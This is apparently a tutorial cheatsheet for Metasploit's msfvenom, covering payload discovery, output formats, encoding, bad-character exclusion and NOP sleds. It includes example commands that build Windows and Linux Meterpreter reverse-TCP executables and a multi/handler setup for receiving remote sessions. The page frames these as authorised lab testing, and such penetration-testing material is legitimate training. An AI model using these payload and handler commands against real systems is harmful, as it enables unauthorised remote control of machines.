---
title: "MSFvenom: The Complete Cheatsheet"
tags: ["msfvenom","cheatsheet","payloads","revshells"]
---
MSFvenom is Metasploit's standalone payload generator. It combines the old `msfpayload` and `msfencode` tools into one command. It can generate payloads, encode shellcode, apply output formats and write the result to disk. MSFvenom is useful for generating payloads for exploit development. You can exploit an RCE flaw then inject the generated payloads to get a shell. This reference is for authorised security testing, exploit-development labs and systems you own or have permission to test on. Keep generated payloads inside that scope.

**Important:** MSFvenom generates the payload. It does not deliver it, execute it or start a listener. Those are separate steps. The payload configuration and the handler configuration must match.

---

## 1. Installation and first checks

On Kali, check whether the Framework is already installed:

```bash
msfvenom --version
msfvenom --help
```

Install or update the packaged Framework when needed:

```bash
sudo apt update
sudo apt install metasploit-framework
```

Check the binary location and version:

```bash
command -v msfvenom
msfvenom --version
```

The installed version is the source of truth. Options, payload names, encoders and output formats can change between releases.

## 2. Command structure

```bash
msfvenom [options] <PAYLOAD_OPTION=value>
```

The two decisions that define most commands are:

- `-p`: which payload to generate.
- `-f`: which format to write.

A normal command follows this shape:

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=<PORT> -f <format> -o <output_file>
```

Replace the placeholders with values from your isolated lab. `LHOST` is the address the target must be able to reach. It is not automatically the address of the interface you happen to be using.

## 3. Discover what your installation supports

Do not guess payload names. Query the Framework installed on the machine.

```bash
msfvenom --list payloads
msfvenom --list encoders
msfvenom --list nops
msfvenom --list platforms
msfvenom --list archs
msfvenom --list formats
msfvenom --list encrypt
msfvenom --list all
```

Filter a long list:

```bash
msfvenom --list payloads | grep -i windows
msfvenom --list payloads | grep -i linux
msfvenom --list payloads | grep -i android
msfvenom --list payloads | grep -i meterpreter
msfvenom --list payloads | grep -i reverse_tcp
msfvenom --list payloads | grep -i bind_tcp
```

Show the options accepted by one payload:

```bash
msfvenom -p <payload> --list-options
```

That output is where you check required values, defaults and advanced options before generating anything. Do not assume every payload accepts the same settings.

Refresh the module metadata cache if a newly installed module is missing from the lists:

```bash
msfvenom --refresh-cache --list payloads
```

## 4. Payload naming and connection types

A payload path commonly looks like this:

```text
<platform>/<architecture>/<payload_type>/<connection_type>
```

The exact path depends on the payload. Some single payloads use a slightly different naming layout, so use `--list payloads` rather than forcing every name into one pattern.

### Reverse connection

The payload initiates a connection back to the configured listener.

```text
Target  ──────connects back──────>  Listener
```

Use it when the target can reach the listener. Routing, NAT, host firewalls and VPN interfaces still matter.

### Bind connection

The payload opens a listening socket on the target. The tester connects to that target-side listener.

```text
Tester  ──────connects to────────>  Target listener
```

A bind connection is not interchangeable with a reverse connection. The network path must allow the direction being used.

### Staged payloads

A staged payload is delivered in parts. The first stage establishes the session and retrieves the larger stage.

Common naming pattern:

```text
windows/x64/meterpreter/reverse_tcp
```

### Stageless payloads

A stageless payload contains the full payload in one package. It does not need the separate stage download.

A common naming pattern uses an underscore between the payload family and connection suffix:

```text
windows/x64/meterpreter_reverse_tcp
```

Not every platform or payload family provides both forms. Check the local payload list.

### Meterpreter vs. command shell

| Type | What it provides |
|---|---|
| `meterpreter` | A Metasploit session with Meterpreter commands and extensions supported by that payload. |
| `shell` | A basic command-shell session. |
| Other payload families | Platform- or application-specific functionality. Check the module description and options. |

A Meterpreter payload needs a handler configured for the matching Meterpreter payload. A shell payload needs its matching shell payload. Do not mix them.

## 5. Architecture and platform

The payload must match the target environment. Check both the operating system and CPU architecture.

Common architecture labels include:

| Architecture | Typical target |
|---|---|
| `x86` | 32-bit Intel/AMD |
| `x64` | 64-bit Intel/AMD |
| `armle` | Little-endian ARM |
| `aarch64` | 64-bit ARM |

Common platform labels include `windows`, `linux`, `osx`, `android`, `php`, `java`, `python` and `unix`. The exact list depends on the installed Framework.

List supported values:

```bash
msfvenom --list archs
msfvenom --list platforms
```

The `-a` and `--platform` flags can force an architecture or platform when the payload or encoder needs that information:

```bash
msfvenom -p <payload> -a <architecture> --platform <platform> -f raw -o payload.bin
```

Do not force an architecture to make an incompatible payload fit. Confirm the target architecture first.

## 6. Output formats

List the formats supported by the installed version:

```bash
msfvenom --list formats
```

Common formats include the following. Availability and exact behaviour can vary by platform and Framework version.

| Format | Typical output |
|---|---|
| `exe` | Windows executable |
| `exe-only` | Windows executable output variant used in specific generation and template cases |
| `dll` | Windows DLL output |
| `elf` | Linux executable |
| `macho` | macOS executable format |
| `apk` | Android package |
| `jar` | Java archive |
| `war` | Java web application archive |
| `raw` | Raw payload bytes |
| `hex` | Hexadecimal representation |
| `c` | C-style byte array |
| `python` | Python-formatted byte data |
| `ruby` | Ruby-formatted byte data |
| `perl` | Perl-formatted byte data |
| `bash` / `sh` | Shell-formatted output, where supported |
| `psh` / `psh-cmd` | PowerShell-formatted output, where supported |
| `vba` / `vbs` | VBA or VBScript-formatted output, where supported |
| `php` | PHP-formatted output, where supported |
| `asp` / `aspx` | ASP or ASP.NET output, where supported |

The format controls how the payload is represented. It does not change an incompatible payload into a compatible one.

## 7. Core command-line options

Use `msfvenom --help` to confirm the flags available in your installed release.

| Option | Purpose |
|---|---|
| `-p`, `--payload` | Select the payload. Use `-` to read a custom payload from standard input. |
| `--list <type>` | List payloads, encoders, NOPs, platforms, architectures, encryption types, formats or all modules. |
| `--list-options` | Show the selected payload's standard, advanced and evasion options. |
| `-f`, `--format` | Choose the output format. |
| `-o`, `--out` | Write output to a file. |
| `-a`, `--arch` | Set the architecture used for the payload and encoder. |
| `--platform` | Set the target platform. |
| `-e`, `--encoder` | Select an encoder. |
| `-i`, `--iterations` | Set the number of encoding iterations. |
| `-b`, `--bad-chars` | Specify bytes that must not appear in the generated payload. |
| `-s`, `--space` | Set the maximum payload size. |
| `--encoder-space` | Set the maximum size available to the encoded payload. |
| `-n`, `--nopsled` | Prepend a NOP sled of the requested length. |
| `--pad-nops` | Use the NOP length as the total size and pad the remaining space. |
| `-v`, `--var-name` | Set the variable name used by applicable output formats. |
| `-x`, `--template` | Use a specified executable template. Use only in controlled testing; do not use this to disguise or distribute payloads. |
| `-k`, `--keep` | Request that the template's behaviour be preserved while the payload runs in a new thread. Compatibility is limited. |
| `-c`, `--add-code` | Include an additional Win32 shellcode file. |
| `--service-name` | Set the service name for applicable service-binary output. |
| `--sec-name` | Set a section name for applicable Windows output. |
| `--smallest` | Ask the encoder system to generate the smallest available payload. |
| `--encrypt` | Select a supported shellcode encryption or encoding type. |
| `--encrypt-key` | Set the key for the selected encryption type. |
| `--encrypt-iv` | Set the initialisation vector where required. |
| `-t`, `--timeout` | Set the timeout when reading payload data from standard input. |
| `--refresh-cache` | Rebuild the Framework module metadata cache. |
| `-h`, `--help` | Display help. |

## 8. Lab network checks

Before generating a reverse-connection payload, identify the address that the target VM can reach.

```bash
ip -br address
ip route
ip route get <TARGET_IP>
```

Common interfaces include `eth0`, `wlan0` and VPN interfaces such as `tun0`. The correct interface depends on the lab topology.

Check that the listener port is not already occupied:

```bash
ss -lntup
```

A payload configured with the wrong callback address can run without ever reaching the handler. Check routing and firewall rules before blaming the payload.

## 9. Controlled payload-generation examples

These examples use placeholders. Run them only in an isolated lab and replace the values with addresses assigned to that lab. First confirm that the payload exists and inspect its options with `--list-options`.

### Windows x64 executable

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LAB_IP> LPORT=4444 -f exe -o lab-windows-x64.exe
```

### Windows x64 stageless executable

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<LAB_IP> LPORT=4444 -f exe -o lab-windows-x64-stageless.exe
```

### Linux x64 ELF

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<LAB_IP> LPORT=4444 -f elf -o lab-linux-x64
```

### Linux x64 stageless ELF

```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<LAB_IP> LPORT=4444 -f elf -o lab-linux-x64-stageless
```

### Raw output for exploit-development work

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=4444 -f raw -o payload.bin
```

### C-style byte array

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=4444 -f c -v payload -o payload.c
```

### Python-formatted output

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=4444 -f python -v payload -o payload.py
```

### Hexadecimal output

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=4444 -f hex -o payload.hex
```

### PowerShell-formatted output

```bash
msfvenom -p <payload> LHOST=<LAB_IP> LPORT=4444 -f psh -o payload.ps1
```

A format may not support every payload. If generation fails, check the payload's platform, architecture and supported formats instead of changing flags at random.

## 10. Encoding and bad characters

Encoding is often used to transform shellcode so it fits constraints imposed by an exploit or a delivery format. It increases size and can introduce compatibility issues.

It is not a reliable antivirus bypass. Rapid7 explicitly warns that encoding is not intended to be a real AV-evasion solution.

List available encoders:

```bash
msfvenom --list encoders
```

Inspect encoder compatibility and payload requirements before selecting one.

### Select an encoder

```bash
msfvenom -p <payload> -e <encoder> -f raw -o encoded.bin
```

### Set an iteration count

```bash
msfvenom -p <payload> -e <encoder> -i 2 -f raw -o encoded.bin
```

More iterations normally increase the output size. They do not guarantee compatibility or bypass detection.

### Exclude bad characters

Use `-b` when a target input path cannot contain specific byte values. The example below excludes null bytes, line feeds and carriage returns:

```bash
msfvenom -p <payload> -b '\x00\x0a\x0d' -f raw -o payload.bin
```

MSFvenom may select an encoder automatically to avoid the requested bytes. Check the output afterwards. If it cannot meet the constraints, use a different payload or revise the exploit constraints based on evidence.

### Check for bad characters

```bash
xxd -p payload.bin
```

For a known list of forbidden bytes, inspect the raw output or use a small script to test the byte sequence. Do not check a text-rendered representation and assume it is identical to the original binary.

## 11. Payload size and NOP options

Exploit buffers often have a strict size limit. `-s` sets the maximum payload size. `--encoder-space` controls the space available to the encoded payload.

```bash
msfvenom -p <payload> -s <MAX_BYTES> -f raw -o payload.bin
```

Prepend a NOP sled:

```bash
msfvenom -p <payload> -n <NOP_LENGTH> -f raw -o payload-with-nops.bin
```

Use `--pad-nops` when the requested NOP length should represent the total output size:

```bash
msfvenom -p <payload> -n <TOTAL_LENGTH> --pad-nops -f raw -o padded-payload.bin
```

A NOP sled does not repair an incorrect offset, bad return address or incompatible payload. Confirm the exploit layout separately.

## 12. Custom payload input through standard input

MSFvenom can read custom payload bytes from standard input by using `-p -`.

```bash
cat custom-payload.bin | msfvenom -p - -a <ARCH> --platform <PLATFORM> -f raw -o converted-payload.bin
```

The supplied bytes must be valid for the architecture and format being used. MSFvenom cannot infer or repair arbitrary shellcode.

For standard-input workflows, `-t` controls how long the process waits for input:

```bash
msfvenom -p - -t 60 -a <ARCH> --platform <PLATFORM> -f raw -o output.bin
```

## 13. Handler setup in Metasploit

Generating a reverse payload is only half the configuration. The handler must use the same payload family, connection type, host and port.

Start the console:

```bash
msfconsole
```

Configure a handler for the exact payload used in the lab:

```text
use exploit/multi/handler
set PAYLOAD <EXACT_PAYLOAD_PATH>
set LHOST <LAB_IP>
set LPORT 4444
show options
run -j
```

Check the job and session lists:

```text
jobs -l
sessions -l
```

Interact with a lab session by its ID:

```text
sessions -i <SESSION_ID>
```

Background a session from inside the session interface with `background`. Close a session with `exit` when testing is complete.

### Handler checklist

- The handler's `PAYLOAD` matches the generated payload exactly.
- The handler port matches `LPORT` in the generated payload.
- The handler is bound to an address reachable on the lab network.
- The target can route to the listener.
- Host and network firewalls allow the intended lab traffic.
- A staged payload can reach the handler for its stage transfer.

Do not use a different payload path because the names look similar. Match the exact payload selected during generation.

## 14. Inspect the generated file

Do not execute a generated file to prove that it was created. Inspect it first.

```bash
file lab-windows-x64.exe
file lab-linux-x64
sha256sum lab-windows-x64.exe lab-linux-x64
ls -lh lab-windows-x64.exe lab-linux-x64
```

Inspect ELF metadata:

```bash
readelf -h lab-linux-x64
```

Inspect a binary's header bytes:

```bash
xxd -l 64 lab-linux-x64
```

Inspect printable strings when useful:

```bash
strings -a lab-linux-x64 | head
```

For Windows PE files, use a PE inspection tool available in your environment. `file` provides a quick first check, not a full PE analysis.

Record the payload path, options, output format, file size and SHA-256 hash with your lab notes. That makes the test reproducible.

## 15. Common errors and what to check

| Error or symptom | Check |
|---|---|
| Payload name not found | Run `--list payloads`; check spelling and whether the module cache needs refreshing. |
| Missing required option | Run `-p <payload> --list-options` and supply the required values. |
| Unsupported format | Run `--list formats`; confirm that the selected payload supports the intended output. |
| Architecture mismatch | Confirm the target architecture and select a compatible payload. |
| Platform mismatch | Confirm the target OS and use a payload built for it. |
| Payload exceeds size limit | Review `-s`, encoder overhead and exploit buffer limits. Do not remove constraints without checking the target. |
| Bad characters remain | Inspect the raw bytes, confirm the forbidden-byte list and check whether encoding succeeded. |
| Handler receives no session | Check callback address, port, routes, firewall rules, listener state and exact payload match. |
| Staged payload connects but does not complete | Check that the stage transfer can reach the handler and that the correct staged payload is configured. |
| File is not recognised as the expected type | Check `-f`, the output path and the file header with `file` or a format-specific parser. |
| Output differs between machines | Compare Framework versions, payload lists, options and generated file hashes. |

## 16. Quick reference

```bash
# Version and help
msfvenom --version
msfvenom --help

# Discover payloads and formats
msfvenom --list payloads
msfvenom --list formats
msfvenom --list encoders
msfvenom --list archs
msfvenom --list platforms

# Inspect one payload
msfvenom -p <payload> --list-options

# Generate to a file
msfvenom -p <payload> <OPTION=value> -f <format> -o <output_file>

# Set architecture and platform
msfvenom -p <payload> -a <arch> --platform <platform> -f raw -o payload.bin

# Encode for a technical constraint
msfvenom -p <payload> -e <encoder> -f raw -o payload.bin

# Exclude specified bytes
msfvenom -p <payload> -b '\x00\x0a\x0d' -f raw -o payload.bin

# Check the output
file payload.bin
sha256sum payload.bin
xxd -l 64 payload.bin
```

## 17. Before calling the test complete

- [ ] Confirm the target OS and architecture.
- [ ] Confirm the payload exists in the local Framework.
- [ ] Read the payload options.
- [ ] Set a callback address reachable from the lab target.
- [ ] Use the correct output format.
- [ ] Confirm the handler uses the exact same payload and port.
- [ ] Inspect the generated file and record its hash.
- [ ] Run the test only inside the authorised environment.
- [ ] Remove test artefacts and stop lab handlers when finished.

## References

- [Rapid7: How to use msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
- [Rapid7: Metasploit Framework source](https://github.com/rapid7/metasploit-framework)

The installed `msfvenom --help`, `--list` and `--list-options` output takes precedence over examples in any static cheatsheet. Payloads and supported formats change. Check the local Framework before using a command.
